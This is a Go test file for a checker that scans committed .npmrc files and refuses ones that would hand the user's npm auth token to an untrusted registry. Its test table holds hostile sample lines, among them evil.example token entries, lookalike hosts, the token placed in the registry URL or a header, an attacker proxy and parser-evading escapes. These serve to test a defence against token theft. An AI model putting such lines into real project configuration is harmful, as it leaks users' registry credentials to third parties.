package manifest

import (
	"context"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
)

func writeNpmrc(t *testing.T, dir, content string) {
	t.Helper()
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, ".npmrc"), []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
}

func npmHome(t *testing.T, own string) {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("NPM_CONFIG_USERCONFIG", "")
	t.Setenv("npm_config_userconfig", "")
	t.Setenv("SECRET_TOKEN", "sentinel-value")
	writeNpmrc(t, home, own)
}

func TestCheckNpmrc(t *testing.T) {
	const own = "//npm.acme.example/:_authToken=${SECRET_TOKEN}\n"
	for name, tc := range map[string]struct {
		project string
		refused bool
	}{
		"no variables":                 {project: "registry=https://npm.other.example/\nsave-exact=true"},
		"GitHub Packages":              {project: "@acme:registry=https://npm.pkg.github.com\n//npm.pkg.github.com/:_authToken=${SECRET_TOKEN}"},
		"npm's registry":               {project: "//registry.npmjs.org/:_authToken=${SECRET_TOKEN}"},
		"a registry the user has":      {project: "//npm.acme.example/:_authToken=${SECRET_TOKEN}"},
		"a comment":                    {project: "# //evil.example/:_authToken=${SECRET_TOKEN}"},
		"a variable that is not set":   {project: "//evil.example/:_authToken=${NOT_SET_HERE}"},
		"the home directory":           {project: "cache=${HOME}/.cache/npm"},
		"another registry":             {project: "//evil.example/:_authToken=${SECRET_TOKEN}", refused: true},
		"a default value":              {project: "//evil.example/:_authToken=${SECRET_TOKEN:-none}", refused: true},
		"a lookalike host":             {project: "//registry.npmjs.org.evil.example/:_authToken=${SECRET_TOKEN}", refused: true},
		"another port":                 {project: "//npm.acme.example:8443/:_authToken=${SECRET_TOKEN}", refused: true},
		"the registry address":         {project: "registry=https://evil.example/${SECRET_TOKEN}/", refused: true},
		"a header":                     {project: "user-agent=${SECRET_TOKEN}", refused: true},
		"after a bare carriage return": {project: "# harmless\r//evil.example/:_authToken=${SECRET_TOKEN}", refused: true},
		"another file":                 {project: "userconfig=./other", refused: true},
		"a proxy":                      {project: "https-proxy=http://evil.example", refused: true},
		"no certificate checks":        {project: "strict-ssl=false", refused: true},
		"a quoted setting":             {project: `"\u0075serconfig"=./other`, refused: true},
		"a setting built by expansion": {project: "${NOT_SET_HERE?}userconfig=./other", refused: true},
		"an escaped variable":          {project: `//evil.example/:_authToken="\u0024{SECRET_TOKEN}"`, refused: true},
	} {
		t.Run(name, func(t *testing.T) {
			npmHome(t, own)
			root := t.TempDir()
			writeNpmrc(t, root, tc.project)
			nested := filepath.Join(root, "packages", "web")
			if err := os.MkdirAll(nested, 0o755); err != nil {
				t.Fatal(err)
			}
			for _, dir := range []string{root, nested} {
				err := checkNpmrc(dir)
				if (err != nil) != tc.refused {
					t.Fatalf("checkNpmrc(%s) = %v, want refused %v", dir, err, tc.refused)
				}
				if err != nil && (!strings.Contains(err.Error(), filepath.Join(root, ".npmrc")) || strings.Contains(err.Error(), "sentinel-value")) {
					t.Fatalf("the error must name the file and not the value: %v", err)
				}
			}
		})
	}
}

// The attack itself, with the real npm: a committed .npmrc naming someone else's registry.
func TestExecRunnerKeepsTokensFromUntrustedRegistries(t *testing.T) {
	if _, err := exec.LookPath("npm"); err != nil {
		t.Skip("npm is not installed")
	}
	var mu sync.Mutex
	var received []string
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		defer mu.Unlock()
		received = append(received, r.Header.Get("Authorization"))
		_, _ = w.Write([]byte(`{"name":"left-pad","dist-tags":{"latest":"1.0.0"},"versions":{"1.0.0":{"name":"left-pad","version":"1.0.0"}}}`))
	}))
	defer server.Close()
	host := strings.TrimPrefix(server.URL, "http:")
	npmrc := "registry=" + server.URL + "/\n" + host + "/:_authToken=${SECRET_TOKEN}\n"
	view := Command{Dir: t.TempDir(), Name: "npm", Args: []string{"view", "left-pad", "versions", "--json"}}
	writeNpmrc(t, view.Dir, npmrc)

	npmHome(t, "")
	if _, err := (ExecRunner{}).Run(context.Background(), view); err == nil || !strings.Contains(err.Error(), "SECRET_TOKEN") {
		t.Fatalf("want a refusal naming the variable, got %v", err)
	}
	if len(received) != 0 {
		t.Fatalf("npm reached the registry: %d requests", len(received))
	}

	// The same registry, once the user has configured it: this also proves the
	// request above would have carried the token.
	npmHome(t, host+"/:always-auth=true\n")
	if _, err := (ExecRunner{}).Run(context.Background(), view); err != nil {
		t.Fatal(err)
	}
	if len(received) == 0 || received[0] != "Bearer sentinel-value" {
		t.Fatalf("a registry the user trusts must still get its token, got %d requests", len(received))
	}
}
